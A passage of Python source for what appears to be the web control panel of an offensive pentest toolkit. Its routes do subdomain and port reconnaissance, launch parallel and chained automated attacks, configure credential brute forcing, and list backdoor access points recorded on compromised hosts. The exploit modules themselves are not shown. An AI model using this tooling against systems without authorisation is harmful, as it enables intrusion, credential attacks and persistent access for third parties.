        domain = re.sub(r"^https?://", "", domain).split("/")[0].split(":")[0].strip()
        if not domain:
            return jsonify({"error": "domain required"}), 400
        return jsonify(_collect_domain_info(domain))

    # -------------------------------------------------- subdomains API
    @app.route("/api/subdomains", methods=["POST"])
    def api_subdomains():
        data = request.get_json(silent=True) or {}
        domain = (data.get("domain") or data.get("host") or "").strip()
        domain = re.sub(r"^https?://", "", domain).split("/")[0].split(":")[0].strip()
        max_brute = int(data.get("max_brute") or 120)
        if not domain:
            return jsonify({"error": "domain required"}), 400

        def _work() -> None:
            import ipaddress
            try:
                ipaddress.ip_address(domain)
                runner.emit(f"[subdomains] {domain} is an IP address — skipping subdomain lookup.", "info")
                runner.push_result("subdomains", {"domain": domain, "subdomains": [], "skipped": True})
                return
            except ValueError:
                pass

            from modules.subdomain_finder import find_subdomains, save_report
            runner.emit(f"[subdomains] Enumerating subdomains (crt.sh + DNS brute-force) for {domain} ...", "info")
            report = find_subdomains(
                domain,
                use_crtsh=True,
                use_bruteforce=True,
                max_brute=max_brute,
                http_probe=True,
                verbose=False,
            )
            alive = [s for s in report.subdomains if not s.is_wildcard]
            try:
                save_report(report)
            except Exception:
                pass

            items = [
                {
                    "subdomain": s.subdomain,
                    "ip": s.ip,
                    "status": s.status,
                    "http_status": s.http_status,
                    "source": s.source,
                }
                for s in alive
            ]
            runner.push_result("subdomains", {
                "domain": domain,
                "subdomains": items,
                "total": len(items),
            })
            runner.emit(f"[subdomains] Discovered {len(items)} active subdomain(s) for {domain}", "success")

        runner.run_in_thread(_work, kind="subdomains", slot=1)
        return jsonify({"status": "started", "domain": domain})

    # -------------------------------------------------- auto recon API (parallel)
    @app.route("/api/auto_recon", methods=["POST"])
    def api_auto_recon():
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or data.get("domain") or "").strip()
        host = re.sub(r"^https?://", "", host).split("/")[0].split(":")[0].strip()
        profile = (data.get("profile") or "all").strip().lower()
        services = data.get("services") or _SCAN_PROFILES.get(profile) or None
        if not host:
            return jsonify({"error": "host required"}), 400

        # Worker 0: Domain details, Owner, WHOIS, CDN/Proxy checker
        def _recon_domain() -> None:
            runner.emit(f"[recon:domain] Checking CDN/Proxy, DNS & WHOIS owner for {host} ...", "info")
            info = _collect_domain_info(host)
            runner.push_result("domain_info", info)
            w = info.get("whois", {})
            owner = w.get("owner") or "Redacted / Private"
            reg = w.get("registrar") or "Unknown"
            cdn_msg = f"PROXIED ({info.get('cdn_name')})" if info.get("proxied") else "DIRECT / UNPROXIED"
            runner.emit(
                f"[recon:domain] IP={info.get('ip') or '?'} | Status={cdn_msg} | Owner={owner} | Registrar={reg}",
                "warning" if info.get("proxied") else "success",
            )

        # Worker 1: Subdomain enumeration
        def _recon_subdomains() -> None:
            import ipaddress
            try:
                ipaddress.ip_address(host)
                runner.emit(f"[recon:subdomains] Target {host} is an IP — skipping subdomain enum.", "info")
                runner.push_result("subdomains", {"domain": host, "subdomains": [], "skipped": True})
                return
            except ValueError:
                pass
            from modules.subdomain_finder import find_subdomains, save_report
            runner.emit(f"[recon:subdomains] Scanning crt.sh + DNS for {host} ...", "info")
            report = find_subdomains(host, use_crtsh=True, use_bruteforce=True, max_brute=100, http_probe=True, verbose=False)
            alive = [s for s in report.subdomains if not s.is_wildcard]
            try:
                save_report(report)
            except Exception:
                pass
            items = [
                {
                    "subdomain": s.subdomain,
                    "ip": s.ip,
                    "status": s.status,
                    "http_status": s.http_status,
                    "source": s.source,
                }
                for s in alive
            ]
            runner.push_result("subdomains", {"domain": host, "subdomains": items, "total": len(items)})
            runner.emit(f"[recon:subdomains] Found {len(items)} subdomain(s)", "success")

        # Worker 2: Open port & service detection
        def _recon_ports() -> None:
            from modules.port_scanner import scan_target, render_scan_summary
            from modules.origin_ip import is_cdn_ip
            import socket
            runner.emit(f"[recon:ports] Scanning open ports on {host} (profile={profile}) ...", "info")
            is_cdn = False
            try:
                resolved_ips = [info[4][0] for info in socket.getaddrinfo(host, None)]
                is_cdn = any(is_cdn_ip(ip) for ip in resolved_ips)
            except Exception:
                pass
            targets = scan_target(host, services)
            try:
                render_scan_summary(host, targets)
            except Exception:
                pass
            runner.push_result("scan", {
                "host": host,
                "is_cdn": is_cdn,
                "targets": [
                    {"host": t.host, "port": t.port, "service": t.service, "version": t.version}
                    for t in targets
                ],
            })
            runner.emit(f"[recon:ports] Detected {len(targets)} open service(s)", "success")

        runner.run_in_thread(_recon_domain, kind="recon-domain", slot=0)
        runner.run_in_thread(_recon_subdomains, kind="recon-subdomains", slot=1)
        runner.run_in_thread(_recon_ports, kind="recon-ports", slot=2)
        return jsonify({"status": "started", "host": host, "workers": 3})

    # -------------------------------------------------- parallel attack API
    @app.route("/api/parallel_attack", methods=["POST"])
    def api_parallel_attack():
        data = request.get_json(silent=True) or {}
        tasks = data.get("tasks")

        # Mode A: Explicit list of up to 3 independent tasks for slots 0, 1, 2
        if isinstance(tasks, list) and tasks:
            launched = []
            for idx, task in enumerate(tasks[:3]):
                t_host = (task.get("host") or "").strip()
                t_attack = (task.get("attack") or "").strip()
                t_service = (task.get("service") or "").strip().lower()
                t_port = int(task.get("port") or 0)
                t_cfg = task.get("config") or {}
                t_slot = int(task.get("slot") if task.get("slot") in (0, 1, 2) else idx)
                if not t_host or not t_attack:
                    continue

                def _make_worker(h, s, p, a, c):
                    return lambda: _dispatch(h, s, p, a, c)

                runner.run_in_thread(
                    _make_worker(t_host, t_service, t_port, t_attack, t_cfg),
                    kind=f"parallel-{t_attack}",
                    slot=t_slot,
                )
                launched.append({"slot": t_slot, "attack": t_attack, "host": t_host})
            if not launched:
                return jsonify({"error": "No valid tasks provided"}), 400
            return jsonify({"status": "started", "launched": launched})

        # Mode B: Automated Full-Auto Parallel across 2 or 3 workers
        host = (data.get("host") or "").strip()
        service = (data.get("service") or "http").strip().lower()
        port = int(data.get("port") or (443 if service == "https" else 80))
        workers = max(1, min(3, int(data.get("workers") or 3)))
        config_params = data.get("config") or {}

        if not host:
            return jsonify({"error": "host or tasks required"}), 400

        try:
            from modules.attack_menu import AttackType
            from modules.attack_registry import get_attacks, ATTACK_LABELS
            from modules.attacks.full_auto import _SKIP, _SAFE_MODE_SKIP, _auto_config, _auto_log, is_in_scope
            from modules.target import TargetInfo
            from modules.attack_config import AttackConfig
            from modules.downloads import ensure_dir, host_dir
            from main import DISPATCH
        except Exception as exc:
            return jsonify({"error": str(exc)}), 500

        target = TargetInfo(host=host, port=port, version="Unknown", service=service)
        base_cfg = AttackConfig(attack_type=AttackType.FULL_AUTO, http_use_tls=(service == "https" or port in (443, 8443)))
        if not is_in_scope(host, base_cfg):
            return jsonify({"error": f"Target {host} is outside allowed scope"}), 400

        ensure_dir_path = None
        try:
            ensure_dir_path = ensure_dir(host_dir(host))
        except OSError:
            pass
        skip = set(_SKIP) | (_SAFE_MODE_SKIP if getattr(base_cfg, "safe_mode", True) else set())
        ordered = [a for a in reversed(get_attacks(service)) if a not in skip and a in DISPATCH]
        if not ordered:
            return jsonify({"error": f"No parallelizable attacks for service {service}"}), 400

        # Shard attacks round-robin across N worker slots (up to 3)
        buckets = [[] for _ in range(workers)]
        for i, atk in enumerate(ordered):
            buckets[i % workers].append(atk)

        try:
            log_path = _auto_log(target) if ensure_dir_path else ""
        except OSError:
            log_path = ""

        def _run_bucket(worker_idx: int, atks: list):
            runner.emit(f"[Worker {worker_idx + 1}] Starting {len(atks)} automated modules on {host}:{port}", "system")
            for idx_a, atk in enumerate(atks, 1):
                label = ATTACK_LABELS.get(atk, atk.value)
                runner.emit(f"\n[Worker {worker_idx + 1}] ({idx_a}/{len(atks)}) ▶ {label}", "info")
                cfg = _auto_config(atk, target, base_cfg, [], log_path)
                if config_params.get("http_path"):
                    cfg.http_path = str(config_params["http_path"])
                try:
                    raw_res = DISPATCH[atk](target, cfg)
                    if raw_res is not None:
                        from modules.finding import FindingResult, VerificationStatus
                        from modules.attacks.attack_chain import run_attack_chain
                        findings = raw_res if isinstance(raw_res, list) else [raw_res]
                        for f in findings:
                            if isinstance(f, FindingResult) and f.verification_status in (
                                VerificationStatus.VERIFIED, VerificationStatus.DETECTED
                            ):
                                run_attack_chain(target, cfg, f)
                except Exception as exc:
                    runner.emit(f"[Worker {worker_idx + 1}] Error in {atk.value}: {exc}", "error")
            runner.emit(f"[Worker {worker_idx + 1}] Completed all assigned attacks.", "success")

        launched = []
        for idx in range(workers):
            if buckets[idx]:
                runner.run_in_thread(_run_bucket, idx, buckets[idx], kind=f"auto-worker-{idx}", slot=idx)
                launched.append({"slot": idx, "count": len(buckets[idx]), "attacks": [a.value for a in buckets[idx]]})

        return jsonify({"status": "started", "workers": len(launched), "launched": launched})

    # -------------------------------------------------- CLI launcher API
    @app.route("/api/launch_cli", methods=["POST"])
    def api_launch_cli():
        import shlex
        import subprocess
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        dry_run = bool(data.get("dry_run", True))
        python_bin = sys.executable or "python3"
        main_py = os.path.join(_REPO_ROOT, "main.py")
        cli_cmd = f"cd {shlex.quote(_REPO_ROOT)} && {shlex.quote(python_bin)} {shlex.quote(main_py)}"
        if host:
            cli_cmd += f"  # Target: {host}"

        launched = False
        error = None
        if not dry_run and sys.platform == "darwin":
            try:
                apple_script = (
                    f'tell application "Terminal" to do script '
                    f'"cd {shlex.quote(_REPO_ROOT)} && {shlex.quote(python_bin)} {shlex.quote(main_py)}"'
                )
                subprocess.Popen(["osascript", "-e", apple_script])
                launched = True
            except Exception as exc:
                error = str(exc)

        return jsonify({
            "command": cli_cmd,
            "launched": launched,
            "platform": sys.platform,
            "error": error,
        })

    # -------------------------------------------------- attack history API
    def _read_host_access_points(hpath: str) -> list:
        aps = []
        json_path = os.path.join(hpath, "access_points.json")
        jsonl_path = os.path.join(hpath, "access_points.jsonl")
        if os.path.isfile(json_path):
            try:
                with open(json_path, encoding="utf-8") as fh:
                    loaded = json.load(fh)
                    if isinstance(loaded, list):
                        aps.extend(loaded)
            except Exception:
                pass
        if os.path.isfile(jsonl_path):
            try:
                with open(jsonl_path, encoding="utf-8") as fh:
                    for line in fh:
                        line = line.strip()
                        if line:
                            try:
                                aps.append(json.loads(line))
                            except Exception:
                                pass
            except Exception:
                pass
        return aps

    @app.route("/api/attack_history", methods=["GET"])
    def api_attack_history():
        try:
            from modules.downloads import DEFAULT_DOWNLOAD_DIR
        except Exception:
            DEFAULT_DOWNLOAD_DIR = os.path.join(_REPO_ROOT, "downloads")

        history = []
        if not os.path.isdir(DEFAULT_DOWNLOAD_DIR):
            return jsonify({"history": [], "total_hosts": 0})

        for host_dir_name in sorted(os.listdir(DEFAULT_DOWNLOAD_DIR)):
            hpath = os.path.join(DEFAULT_DOWNLOAD_DIR, host_dir_name)
            if not os.path.isdir(hpath) or host_dir_name.startswith("."):
                continue

            files = []
            total_bytes = 0
            oldest = None
            newest = None
            attack_types = set()

            for root, _, fnames in os.walk(hpath):
                for fname in fnames:
                    if fname.startswith("."):
                        continue
                    fpath = os.path.join(root, fname)
                    sz = os.path.getsize(fpath)
                    mtime = os.path.getmtime(fpath)
                    total_bytes += sz
                    files.append(fname)
                    if oldest is None or mtime < oldest:
                        oldest = mtime
                    if newest is None or mtime > newest:
                        newest = mtime
                    fname_lower = fname.lower()
                    if "sqli" in fname_lower or "sql" in fname_lower:
                        attack_types.add("sqli")
                    elif "dir" in fname_lower or "spider" in fname_lower:
                        attack_types.add("dirmap")
                    elif "subdomain" in fname_lower:
                        attack_types.add("subdomains")
                    elif "access_points" in fname_lower:
                        attack_types.add("shell_access")
                    elif "config" in fname_lower or "wp-config" in fname_lower:
                        attack_types.add("config_extract")
                    elif "source" in fname_lower or "intel" in fname_lower:
                        attack_types.add("file_intel")
                    elif "scan" in fname_lower or "port" in fname_lower:
                        attack_types.add("port_scan")
                    elif "full_auto" in fname_lower:
                        attack_types.add("full_auto")
                    else:
                        attack_types.add("exploit")

            aps = _read_host_access_points(hpath)
            if aps:
                attack_types.add("shell_access")

            history.append({
                "host": host_dir_name,
                "file_count": len(files),
                "total_bytes": total_bytes,
                "attack_types": sorted(attack_types),
                "access_points": len(aps),
                "latest_access": aps[-1] if aps else None,
                "first_seen": time.strftime("%Y-%m-%d %H:%M", time.localtime(oldest)) if oldest else None,
                "last_seen": time.strftime("%Y-%m-%d %H:%M", time.localtime(newest)) if newest else None,
            })

        history.sort(key=lambda x: x["last_seen"] or "", reverse=True)
        return jsonify({"history": history, "total_hosts": len(history)})

    # -------------------------------------------------- backdoors API (all hosts)
    @app.route("/api/backdoors", methods=["GET"])
    def api_backdoors():
        try:
            from modules.downloads import DEFAULT_DOWNLOAD_DIR
        except Exception:
            DEFAULT_DOWNLOAD_DIR = os.path.join(_REPO_ROOT, "downloads")

        all_backdoors = []
        if not os.path.isdir(DEFAULT_DOWNLOAD_DIR):
            return jsonify({"backdoors": [], "total": 0})

        for host_dir_name in sorted(os.listdir(DEFAULT_DOWNLOAD_DIR)):
            hpath = os.path.join(DEFAULT_DOWNLOAD_DIR, host_dir_name)
            if not os.path.isdir(hpath) or host_dir_name.startswith("."):
                continue
            for ap in _read_host_access_points(hpath):
                item = dict(ap)
                item["_host"] = item.get("host") or host_dir_name
                all_backdoors.append(item)

        all_backdoors.sort(key=lambda x: x.get("timestamp", ""), reverse=True)
        return jsonify({"backdoors": all_backdoors, "total": len(all_backdoors)})

    # ---- FILE INTELLIGENCE: parse a downloaded file for references ----
    @app.route("/api/file_intel", methods=["POST"])
    def api_file_intel():
        from modules.downloads import DEFAULT_DOWNLOAD_DIR

        data = request.get_json(silent=True) or {}
        file_path = (data.get("file_path") or "").strip()
        host = (data.get("host") or "").strip()
        port_num = int(data.get("port") or 80)
        service = (data.get("service") or "http").strip().lower()

        if not file_path:
            return jsonify({"error": "file_path required"}), 400
        if not host:
            return jsonify({"error": "host required"}), 400
        if ".." in file_path.replace("\\", "/").split("/"):
            return jsonify({"error": "invalid file_path"}), 400

        downloads_root = os.path.realpath(DEFAULT_DOWNLOAD_DIR)
        rel = file_path.replace("\\", "/").lstrip("/")
        if rel.startswith("downloads/"):
            rel = rel[len("downloads/"):]
        resolved = (
            os.path.realpath(file_path)
            if os.path.isabs(file_path)
            else os.path.realpath(os.path.join(downloads_root, rel))
        )
        try:
            if os.path.commonpath([downloads_root, resolved]) != downloads_root:
                return jsonify({"error": "file_path must reside inside downloads directory"}), 400
        except ValueError:
            return jsonify({"error": "invalid file_path"}), 400

        if not os.path.isfile(resolved):
            return jsonify({"error": f"File not found: {file_path}"}), 404

        def _work() -> None:
            try:
                from modules.target import TargetInfo
                from modules.attack_config import AttackConfig
                from modules.attacks.source_file_intelligence import run_on_file
                target = TargetInfo(host=host, port=port_num, service=service, version="")
                config = AttackConfig(attack_type=None, http_use_tls=(service == "https"))
                findings = run_on_file(resolved, target, config, depth=0)
                runner.emit(
                    f"[file_intel] Done — {len(findings)} findings from "
                    f"{os.path.basename(resolved)}",
                    "success",
                )
                for f in findings:
                    if hasattr(f, "is_actionable") and f.is_actionable():
                        runner.emit(
                            f"  ✓ [{f.severity.value}] {f.vuln_name}",
                            "success" if "VERIFIED" in str(f.verification_status) else "warning",
                        )
            except Exception as exc:
                runner.emit(f"[file_intel] Error: {exc}", "error")

        runner.run_in_thread(_work, kind="file_intel")
        return jsonify({"status": "started"})

    return app


# ---------------------------------------------------------------- dispatch
def _dispatch(host: str, service: str, port: int, attack_value: str, config_params: dict = None) -> None:
    """
    Map an AttackType value → the actual module call in main.DISPATCH.
    Every branch runs inside runner.run_in_thread(), so its stdout/stderr
    (including Rich console output) is streamed live to the browser.
    """
    from modules.attack_menu import AttackType
    from modules.target import TargetInfo
    from modules.attack_config import AttackConfig, CredentialMode
    from main import DISPATCH
    from web_gui import runner as R

    config_params = config_params or {}

    try:
        atk_type = AttackType(attack_value)
    except ValueError:
        R.emit(f"[dispatch] Unknown attack type '{attack_value}'", "error")
        return

    # Infer service/port defaults if missing
    if not port:
        port_defaults = {
            "mysql": 3306, "ftp": 21, "ssh": 22, "smtp": 25,
            "redis": 6379, "mongo": 27017, "postgres": 5432, "mssql": 1433,
            "http": 80, "https": 443, "vnc": 5900, "ldap": 389, "telnet": 23,
        }
        port = port_defaults.get(service, 80 if service == "http" else 443 if service == "https" else 3306)

    if not service:
        if port in (443, 8443):
            service = "https"
        elif port in (80, 8080, 8000, 5000):
            service = "http"
        elif port in (3306, 3307):
            service = "mysql"
        elif port in (21, 2121):
            service = "ftp"
        elif port == 22:
            service = "ssh"
        else:
            service = "http"

    target = TargetInfo(host=host, port=port, version="Unknown", service=service)
    config = AttackConfig(attack_type=atk_type)

    # Populate configuration fields from user inputs
    if config_params.get("username"):
        config.username_value = str(config_params["username"])
        config.username_mode = CredentialMode.FIXED
    if config_params.get("password"):
        config.password_value = str(config_params["password"])
        config.password_mode = CredentialMode.FIXED
    if config_params.get("wordlist"):
        config.password_file = str(config_params["wordlist"])
        config.password_mode = CredentialMode.RANDOM_FROM_LIST
    if config_params.get("http_path"):
        config.http_path = str(config_params["http_path"])
    if config_params.get("http_method"):
        config.http_method = str(config_params["http_method"])
    if config_params.get("http_params"):
        config.http_params = str(config_params["http_params"])
    if "tls" in config_params:
        config.http_use_tls = bool(config_params["tls"])
    else:
        config.http_use_tls = (service == "https" or port in (443, 8443))

    if atk_type in DISPATCH:
        R.emit(
            f"\n[>] EXECUTING: {atk_type.value.upper()} → {service.upper()} {host}:{port}",
            "success",
        )
        try:
            DISPATCH[atk_type](target, config)
        except Exception as exc:
            R.emit(f"[!] Attack runtime exception: {exc}", "error")
            R.emit(traceback.format_exc(), "error")
    else:
        R.emit(f"[!] Attack '{attack_value}' has no registered dispatch handler.", "error")


def _find_available_port(host: str, preferred: int = 5000) -> int:
    """Find preferred port or fallback to next available (avoids macOS AirPlay Receiver conflict on 5000)."""
    import socket
    for p in (preferred, 5001, 8080, 8888, 5050):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            try:
                s.bind((host, p))
                return p
            except OSError:
                continue
    return preferred


# -------------------------------------------------------------- run server
def run_server(
    host: str = "127.0.0.1",
    port: int = 5000,
    open_browser: bool = True,
) -> None:
    """Start the Flask server and open the browser."""
    runner.attach_rich()          # ensure Rich output is streamed
    app = create_app()

    port = _find_available_port(host, port)
    url = f"http://{host}:{port}"

    print()
    print("  ╔══════════════════════════════════════════════════════════════╗")
    print("  ║           WEB-XPLOIT  //  THE WIRED WEB INTERFACE            ║")
    print("  ╠══════════════════════════════════════════════════════════════╣")
    print(f"  ║   Listening  : {url:<45}║")
    print("  ║   Mode       : Cyber Red // Multi-View Pentest Suite        ║")
    print("  ║   Shutdown   : Ctrl + C                                     ║")
    print("  ╚══════════════════════════════════════════════════════════════╝")
    print()

    if open_browser:
        def _open() -> None:
            time.sleep(1.2)
            try:
                webbrowser.open(url)
            except Exception:
                pass

        threading.Thread(target=_open, daemon=True).start()

    app.run(
        host=host,
        port=port,
        debug=False,
        use_reloader=False,
        threaded=True,
    )


if __name__ == "__main__":
    run_server()
